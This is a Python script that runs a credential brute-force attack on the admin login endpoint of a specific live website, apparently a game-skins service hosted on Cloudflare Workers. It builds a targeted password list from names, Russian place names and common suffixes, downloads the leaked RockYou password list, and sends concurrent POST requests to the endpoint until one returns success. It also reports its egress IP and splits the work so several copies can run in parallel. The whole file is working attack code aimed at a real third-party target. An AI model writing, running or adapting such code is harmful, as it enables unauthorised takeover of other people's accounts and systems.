import asyncio, aiohttp, sys, time, os, tarfile, io as _io, urllib.request

B = 'https://cergif-skins.studentiknn.workers.dev'
EP = '/api/admin/login'
H = {'User-Agent': 'Mozilla/5.0', 'Connection': 'close'}

start = int(sys.argv[1])
count = int(sys.argv[2])
mins = int(sys.argv[3]) if len(sys.argv) > 3 else 22
idx = int(sys.argv[4]) if len(sys.argv) > 4 else 0

try:
    ip = urllib.request.urlopen('https://api.ipify.org', timeout=10).read().decode()
except Exception:
    ip = '?'
print('egress ip', ip, 'job', idx, 'start', start, flush=True)

BASES = """cergif cergiffff cergifffff cergiffffff cergifskins cergif_skins cergif-skins
studentiknn studentik unlucky134 unlucky lucky wiwiwi wiwiwi123 wiwi manager funtime funtime26 kfg
kfg26 skins skin admin root cergif26 cergif263 cergif2026 cergif2025 cergif2024 cergif123 cergifgg
cergifwp cergifru cergifpro cergifmain cergifdev cergifbot cergiftg cergifkey cergifmod cergifmc
cergifjava cergifjar cergifv10 cergifv11 cergif27 cergif150 cergif134 cergifnn cergifkzn cergif228
nn kzn nizhny nizhniy 52 522 artem saha danil maxs kirill dima sasha egor misha volga oka veta
serov bor dzerzhinsky pavlovo semechinov kstovo dmitrov vyksa sokolsk lyskovo balahna vetluga
cergifmanager managerbot cergiftgbot cergifmanagerbot cergifguard cergifmanager26""".split()

SUFF = """'' 1 12 123 1234 12345 123456 1234567 12345678 123456789 1234567890 01 007 11 13 137 2024 2025 2026
26 263 ! !! @ # . .ru gg wp ka top pro main da net ru 999 777 555 000 100 1000 qwe asd zxc 1q2w3e
1q2w3e4r qazwsx zaq12wsx password admin root toor pass test demo hello qwerty 1111 2222 1212 0000
6969 6666 8888 123qwe 1234qwe q1w2e3r4 q1w2e3 yb1234 dt1234 su v1 v2 v10 v11 27 150 134 26.3 tg bot key
keys hwid guard license mod mc minecraft fabric forge java jar dev prod live site web www api
123abc abc123 zxcvbnm asdfgh passw0rd P@ssw0rd qwe123 asd123 zxc123 1qaz2wsx 1q2w3e4r5t pq0.98
rctyhb dbrqb ghbdtn jdr2 k16 n17 2009 2010 2011 2012 2008 2007 2006 2005 07 08 09 10 00 001 002
100500 111 222 333 444 5555 666 7777 888 9999 12345a a123456 aa123456 ab123456 12qwaszx 111111
000000 123123 112233 121212 777777 555555 666666 888888 999999 1111111 12344321 1q2w3e4r5t6y
7777777 aaaa aaa zzz xzz ccc vvp bbv bdd 228 009001 ni йцукен пароль привет сука блять
qweqwe zxczxc asdfghjkl йцукенгшщзхъ фывапролджэ ёцукенгшщзхъ дсукфхгщзъю ячгфхгщзъю
сука123 пиздец228 димон2007 кринж2008 норм2006 топ1234 лол123 чли123 artemka danilkirill sashka egorik""".split()


def targeted():
    out = []
    seen = set()

    def add(x):
        x = x.strip()
        if x and x not in seen:
            seen.add(x)
            out.append(x)

    for b in BASES:
        for s in SUFF:
            for c in (b + s, (b + s).upper(), (b + s).capitalize()):
                add(c)
            if s:
                for c in (b + '_' + s, (b + '_' + s).upper(), (b + '_' + s).capitalize()):
                    add(c)
    return out


raw = []
URL = 'https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Leaked-Databases/rockyou.txt.tar.gz'
try:
    data = urllib.request.urlopen(URL, timeout=240).read()
    tf = tarfile.open(fileobj=_io.BytesIO(data))
    raw = tf.extractfile(tf.getnames()[0]).read().decode('utf-8', 'ignore').split('\n')
    print('rockyou lines', len(raw), flush=True)
except Exception as e:
    print('rockyou fail', e, flush=True)

rk = [l.strip() for l in raw if l.strip()]
cands = targeted() + rk
print('total cands', len(cands), flush=True)

q = cands[start:start + count]
print('slice', len(q), flush=True)

qi = 0
lock = asyncio.Lock()
found = []


async def hit(s, pw):
    try:
        async with s.post(B + EP, json={'password': pw}, timeout=12, headers=H) as r:
            return r.status, (await r.text())[:200]
    except Exception as e:
        return 0, type(e).__name__


async def runner():
    global qi
    s = aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=40, ttl_dns_cache=600))
    end = time.time() + mins * 60
    win = time.time()
    n = 0
    while time.time() < end and qi < len(q):
        async with lock:
            b = []
            for _ in range(8):
                if qi < len(q):
                    b.append(q[qi])
                    qi += 1
        if not b:
            break
        res = await asyncio.gather(*[hit(s, pw) for pw in b])
        n += len(b)
        for pw, (c, t) in zip(b, res):
            if c == 200:
                print('*** FOUND', repr(pw), t, flush=True)
                found.append(pw)
        win += 190
        await asyncio.sleep(max(0.2, win - time.time()))
    await s.close()
    print('done sent', n, 'found', found, flush=True)


asyncio.run(runner())